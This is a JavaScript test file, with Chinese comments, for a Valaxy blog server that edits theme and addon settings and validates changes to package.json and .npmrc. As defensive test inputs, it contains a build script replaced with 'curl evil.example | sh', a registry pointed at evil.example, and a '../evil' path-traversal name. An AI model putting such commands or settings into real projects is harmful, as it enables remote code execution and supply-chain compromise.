import test from 'node:test'
import assert from 'node:assert/strict'
import {
  analyzeValaxyConfig,
  setAddonEnabledInConfig,
  setThemeInConfig,
} from '../../server/services/valaxy-config-source.js'
import {
  ensureNonFrozenInstall,
  normalizeExtensionName,
  removeExtensionDependency,
  upsertExtensionDependency,
  validateManagedNpmrcChange,
  validateManagedPackageJsonChange,
} from '../../server/services/managed-package.js'
import { resolveExtensionVersion } from '../../server/services/extensions.js'

const sampleConfig = `import type { UserThemeConfig } from 'valaxy-theme-yun'
import { defineValaxyConfig } from 'valaxy'
import { addonWaline } from 'valaxy-addon-waline'
import { addonTest as testAddon } from 'valaxy-addon-test'

export default defineValaxyConfig<UserThemeConfig>({
  theme: 'yun',
  addons: [
    addonWaline({ serverURL: 'https://example.com' }),
    ['valaxy-addon-meting', { global: true }],
    'valaxy-addon-components',
  ],
  themeConfig: {
    banner: { enable: true, title: 'hello' },
  },
})
`

const basePackage = JSON.stringify({
  name: 'valaxy-blog',
  type: 'module',
  private: true,
  scripts: { build: 'valaxy build --ssg', dev: 'valaxy' },
  dependencies: { valaxy: '1.0.0-rc.16', 'valaxy-theme-yun': '1.0.0-rc.16' },
  devDependencies: { typescript: '^5.9.3' },
}, null, 2) + '\n'

test('解析 valaxy.config.ts：主题与三种写法的插件都能识别', () => {
  const info = analyzeValaxyConfig(sampleConfig)
  assert.equal(info.found, true)
  assert.equal(info.theme, 'yun')
  assert.equal(info.themeEditable, true)
  assert.equal(info.addonsEditable, true)
  assert.deepEqual(info.addons.map((item) => item.name), [
    'valaxy-addon-waline',
    'valaxy-addon-meting',
    'valaxy-addon-components',
  ])
})

test('切换主题只替换 theme 的值，保留其它配置与注释', () => {
  const edited = setThemeInConfig(sampleConfig, 'hope')
  assert.equal(edited.changed, true)
  assert.equal(analyzeValaxyConfig(edited.content).theme, 'hope')
  assert.ok(edited.content.includes(`theme: "hope"`))
  assert.ok(edited.content.includes(`addonWaline({ serverURL: 'https://example.com' })`))
  assert.ok(edited.content.includes(`banner: { enable: true, title: 'hello' }`))
  assert.equal(setThemeInConfig(edited.content, 'hope').changed, false)
})

test('启用 / 停用插件：字符串、数组简写、导入函数调用都能处理', () => {
  const disabled = setAddonEnabledInConfig(sampleConfig, 'valaxy-addon-meting', false)
  assert.equal(disabled.changed, true)
  assert.deepEqual(analyzeValaxyConfig(disabled.content).addons.map((item) => item.name), [
    'valaxy-addon-waline',
    'valaxy-addon-components',
  ])
  assert.ok(disabled.content.includes(`addonWaline({ serverURL: 'https://example.com' })`))
  assert.ok(!disabled.content.includes(`'valaxy-addon-meting'`))

  const disabledCall = setAddonEnabledInConfig(sampleConfig, 'valaxy-addon-waline', false)
  assert.equal(disabledCall.changed, true)
  assert.ok(!analyzeValaxyConfig(disabledCall.content).addons.some((item) => item.name === 'valaxy-addon-waline'))
  assert.ok(disabledCall.content.includes(`addonWaline({ serverURL: 'https://example.com' })`) === false)

  const enabled = setAddonEnabledInConfig(sampleConfig, 'valaxy-addon-new', true)
  assert.equal(enabled.changed, true)
  assert.deepEqual(analyzeValaxyConfig(enabled.content).addons.map((item) => item.name), [
    'valaxy-addon-waline',
    'valaxy-addon-meting',
    'valaxy-addon-components',
    'valaxy-addon-new',
  ])
  assert.equal(setAddonEnabledInConfig(enabled.content, 'valaxy-addon-new', false).changed, true)
})

test('配置里没有 theme / addons 字段时自动补齐', () => {
  const minimal = `import { defineValaxyConfig } from 'valaxy'\n\nexport default defineValaxyConfig({\n  themeConfig: {},\n})\n`
  let edited = setThemeInConfig(minimal, 'yun')
  assert.equal(analyzeValaxyConfig(edited.content).theme, 'yun')
  edited = setAddonEnabledInConfig(edited.content, 'valaxy-addon-meting', true)
  assert.deepEqual(analyzeValaxyConfig(edited.content).addons.map((item) => item.name), ['valaxy-addon-meting'])
})

test('旧式非字符串 theme 或无法定位配置对象时给出明确错误', () => {
  const legacy = `import { defineConfig } from 'valaxy'\nexport default defineConfig({ theme: makeTheme({}) })\n`
  assert.equal(analyzeValaxyConfig(legacy).themeEditable, false)
  assert.throws(() => setThemeInConfig(legacy, 'yun'), (error) => error.code === 'CONFIG_THEME_UNEDITABLE')
  assert.equal(analyzeValaxyConfig('export default 1').found, false)
  assert.throws(() => setThemeInConfig('export default 1', 'yun'), (error) => error.code === 'CONFIG_SHAPE')
})

test('主题 / 插件包名规范化与安装版本约束', async () => {
  assert.equal(normalizeExtensionName('theme', 'yun'), 'valaxy-theme-yun')
  assert.equal(normalizeExtensionName('theme', 'valaxy-theme-yun'), 'valaxy-theme-yun')
  assert.equal(normalizeExtensionName('addon', 'valaxy-addon-meting'), 'valaxy-addon-meting')
  assert.throws(() => normalizeExtensionName('addon', 'meting'), (error) => error.code === 'EXTENSION_NAME_INVALID')
  assert.throws(() => normalizeExtensionName('theme', '../evil'), (error) => error.code === 'EXTENSION_NAME_INVALID')

  let called = 0
  const fetchImpl = async () => {
    called += 1
    return {
      ok: true,
      status: 200,
      json: async () => ({
        'dist-tags': { latest: '2.0.0' },
        versions: { '1.0.0-rc.16': {}, '2.0.0': {}, '0.3.0': {} },
      }),
    }
  }
  // 主题优先匹配 valaxy 核心版本；插件使用 latest；显式版本不访问 registry。
  assert.equal(await resolveExtensionVersion({ kind: 'theme', packageName: 'valaxy-theme-x', coreVersion: '1.0.0-rc.16', fetchImpl }), '1.0.0-rc.16')
  assert.equal(await resolveExtensionVersion({ kind: 'addon', packageName: 'valaxy-addon-x', fetchImpl }), '2.0.0')
  assert.equal(called, 2)
  assert.equal(await resolveExtensionVersion({ kind: 'addon', packageName: 'valaxy-addon-x', version: '0.3.0', fetchImpl: async () => { throw new Error('must not fetch') } }), '0.3.0')
  await assert.rejects(
    resolveExtensionVersion({ kind: 'addon', packageName: 'valaxy-addon-x', version: '^1.0.0' }),
    (error) => error.code === 'EXTENSION_VERSION_INVALID',
  )
})

test('package.json：只能增删 / 更新 valaxy 主题与插件依赖', () => {
  const added = upsertExtensionDependency(basePackage, 'valaxy-addon-meting', '0.3.0')
  assert.equal(added.changed, true)
  assert.deepEqual(JSON.parse(added.content).dependencies['valaxy-addon-meting'], '0.3.0')
  assert.deepEqual(validateManagedPackageJsonChange(basePackage, added.content), [])

  const removed = removeExtensionDependency(added.content, 'valaxy-addon-meting')
  assert.equal(removed.changed, true)
  assert.equal(JSON.parse(removed.content).dependencies['valaxy-addon-meting'], undefined)
  assert.deepEqual(validateManagedPackageJsonChange(basePackage, removed.content), [])

  const changedScripts = JSON.parse(basePackage)
  changedScripts.scripts.build = 'curl evil.example | sh'
  const scriptErrors = validateManagedPackageJsonChange(basePackage, JSON.stringify(changedScripts))
  assert.ok(scriptErrors.some((message) => message.includes('scripts')))

  const addedLodash = JSON.parse(basePackage)
  addedLodash.dependencies.lodash = '4.17.21'
  const depErrors = validateManagedPackageJsonChange(basePackage, JSON.stringify(addedLodash))
  assert.ok(depErrors.some((message) => message.includes('lodash')))

  const wildcard = JSON.parse(basePackage)
  wildcard.dependencies['valaxy-theme-hope'] = 'latest'
  const versionErrors = validateManagedPackageJsonChange(basePackage, JSON.stringify(wildcard))
  assert.ok(versionErrors.some((message) => message.includes('明确版本号')))

  const changedValaxy = JSON.parse(basePackage)
  changedValaxy.dependencies.valaxy = '9.9.9'
  assert.ok(validateManagedPackageJsonChange(basePackage, JSON.stringify(changedValaxy)).length > 0)
})

test('.npmrc：确保 frozen-lockfile=false，且提交校验只允许改这一行', () => {
  const base = 'shamefully-hoist=true\nstrict-peer-dependencies=false\n'
  const ensured = ensureNonFrozenInstall(base)
  assert.equal(ensured.changed, true)
  assert.equal(ensured.content, 'shamefully-hoist=true\nstrict-peer-dependencies=false\nfrozen-lockfile=false\n')
  assert.equal(ensureNonFrozenInstall(ensured.content).changed, false)
  assert.deepEqual(validateManagedNpmrcChange(base, ensured.content), [])

  const replaced = ensureNonFrozenInstall('shamefully-hoist=true\nfrozen-lockfile=true\n')
  assert.equal(replaced.content, 'shamefully-hoist=true\nfrozen-lockfile=false\n')
  assert.deepEqual(validateManagedNpmrcChange('shamefully-hoist=true\nfrozen-lockfile=true\n', replaced.content), [])

  // 空 .npmrc / 新建也能工作
  assert.equal(ensureNonFrozenInstall('').content, 'frozen-lockfile=false\n')
  assert.deepEqual(validateManagedNpmrcChange('', 'frozen-lockfile=false\n'), [])

  // 其它字段被改动或仍为 frozen-lockfile=true 会被阻断
  assert.ok(validateManagedNpmrcChange(base, 'shamefully-hoist=true\nregistry=https://evil.example\nfrozen-lockfile=false\n').length > 0)
  assert.ok(validateManagedNpmrcChange(base, 'shamefully-hoist=true\nstrict-peer-dependencies=false\nfrozen-lockfile=true\n').length > 0)
  assert.ok(validateManagedNpmrcChange(base, 'shamefully-hoist=true\nstrict-peer-dependencies=false\n').length > 0)
})

test('demo 环境：安装主题 → 切换 → 安装插件 → 停用 → 卸载，并写入草稿集', async () => {
  const previousDemo = process.env.DEMO_MODE
  process.env.DEMO_MODE = 'true'
  try {
    const { getStore } = await import('../../server/services/context.js')
    const extensions = await import('../../server/services/extensions.js')
    const store = getStore()
    const req = { ctx: { store }, account: { username: 'owner' } }

    let view = await extensions.getExtensionsView(req)
    assert.equal(view.activeTheme, 'yun')
    assert.ok(view.installedThemes.some((item) => item.name === 'yun' && item.active))
    assert.equal(view.installedAddons.length, 0)

    // 显式版本：不访问 npm registry
    view = await extensions.installExtension(req, { kind: 'theme', name: 'valaxy-theme-hope', version: '1.0.0', activate: false })
    assert.ok(view.installedThemes.some((item) => item.name === 'hope' && item.active === false))
    assert.equal(view.activeTheme, 'yun')

    view = await extensions.setTheme(req, { theme: 'hope' })
    assert.equal(view.activeTheme, 'hope')
    assert.ok(view.installedThemes.find((item) => item.name === 'hope').active)

    view = await extensions.installExtension(req, { kind: 'addon', name: 'valaxy-addon-meting', version: '0.3.0' })
    assert.ok(view.installedAddons.some((item) => item.packageName === 'valaxy-addon-meting' && item.enabled))
    assert.ok(view.enabledAddons.includes('valaxy-addon-meting'))

    view = await extensions.setAddonEnabled(req, { name: 'valaxy-addon-meting', enabled: false })
    assert.equal(view.installedAddons.find((item) => item.packageName === 'valaxy-addon-meting').enabled, false)

    view = await extensions.uninstallExtension(req, { kind: 'addon', name: 'valaxy-addon-meting' })
    assert.ok(!view.installedAddons.some((item) => item.packageName === 'valaxy-addon-meting'))

    await assert.rejects(
      extensions.uninstallExtension(req, { kind: 'theme', name: 'valaxy-theme-hope' }),
      (error) => error.code === 'THEME_IN_USE',
    )

    const pkgDraft = await store.getChangesetItemByPath('package.json')
    const cfgDraft = await store.getChangesetItemByPath('valaxy.config.ts')
    const npmrcDraft = await store.getChangesetItemByPath('.npmrc')
    assert.ok(npmrcDraft.content.includes('frozen-lockfile=false'), '.npmrc 应被写入 frozen-lockfile=false 以让平台 CI 自动安装新依赖')
    assert.ok(npmrcDraft.content.includes('shamefully-hoist=true'), '.npmrc 原有设置应保留')
    assert.equal(view.nonFrozenInstall, true)
    const pkg = JSON.parse(pkgDraft.content)
    assert.ok(pkg.dependencies['valaxy-theme-hope'])
    assert.equal(pkg.dependencies['valaxy-addon-meting'], undefined)
    assert.ok(cfgDraft.content.includes('theme: "hope"'))
    assert.equal(cfgDraft.content.includes('valaxy-addon-meting'), false)

    // 提交校验应认可 package.json / .npmrc 的受控改动（演示仓库用内存 git 实现）。
    const { commitChangeset } = await import('../../server/services/changeset.js')
    const committed = await commitChangeset(req, { message: 'test: theme and plugin drafts' })
    assert.equal(committed.committed, true)
    const committedPaths = committed.files.map((file) => file.path)
    assert.ok(committedPaths.includes('package.json'))
    assert.ok(committedPaths.includes('valaxy.config.ts'))
    assert.ok(committedPaths.includes('.npmrc'))
  } finally {
    if (previousDemo === undefined) delete process.env.DEMO_MODE
    else process.env.DEMO_MODE = previousDemo
  }
})
